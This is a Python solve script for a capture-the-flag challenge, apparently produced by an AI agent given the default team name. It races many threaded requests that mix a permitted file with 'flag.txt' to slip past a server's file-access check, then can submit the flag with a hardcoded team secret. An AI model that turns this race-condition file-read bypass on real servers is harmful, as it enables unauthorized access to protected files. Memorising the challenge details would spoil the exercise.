#!/usr/bin/env python3
import argparse
import http.cookiejar
import re
import threading
import time
import urllib.request
from pathlib import Path
import sys

sys.path.append(str(Path(__file__).resolve().parents[1] / "common"))
from ctf_client import CTFClient

CHAL_ID = "chal-yozd2x0uq"
BASE = "http://ctf.hackimpott.de:1320/"
FLAG_RE = re.compile(rb"\{flag:[^}]+\}")


def exploit(timeout_seconds: int = 45) -> str:
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    opener.open(BASE, timeout=10).read()

    cookie = None
    for c in cj:
        if c.name == "ctf_session":
            cookie = f"{c.name}={c.value}"
            break
    if not cookie:
        raise RuntimeError("No ctf_session cookie")

    found = {"value": None}
    lock = threading.Lock()

    def req(path: str):
        if found["value"] is not None:
            return
        try:
            r = urllib.request.Request(BASE + path, headers={"Cookie": cookie})
            body = urllib.request.urlopen(r, timeout=4).read()
            m = FLAG_RE.search(body)
            if m:
                with lock:
                    if found["value"] is None:
                        found["value"] = m.group(0).decode("latin1")
        except Exception:
            pass

    start = time.time()
    while time.time() - start < timeout_seconds and found["value"] is None:
        threads = []
        for i in range(60):
            p = "?file=worker.go" if i % 3 else "?file=flag.txt"
            t = threading.Thread(target=req, args=(p,))
            t.daemon = True
            threads.append(t)
        for t in threads:
            t.start()
        for t in threads:
            t.join()

    if found["value"] is None:
        raise RuntimeError("Race failed")
    return found["value"]


def main() -> None:
    p = argparse.ArgumentParser()
    p.add_argument("--submit", action="store_true")
    p.add_argument("--team", default="GPT-5.3-Codex")
    p.add_argument("--secret", default="pommesbude")
    args = p.parse_args()

    flag = exploit()
    print(flag)
    if args.submit:
        c = CTFClient(args.team, args.secret)
        print(c.submit(CHAL_ID, flag))


if __name__ == "__main__":
    main()
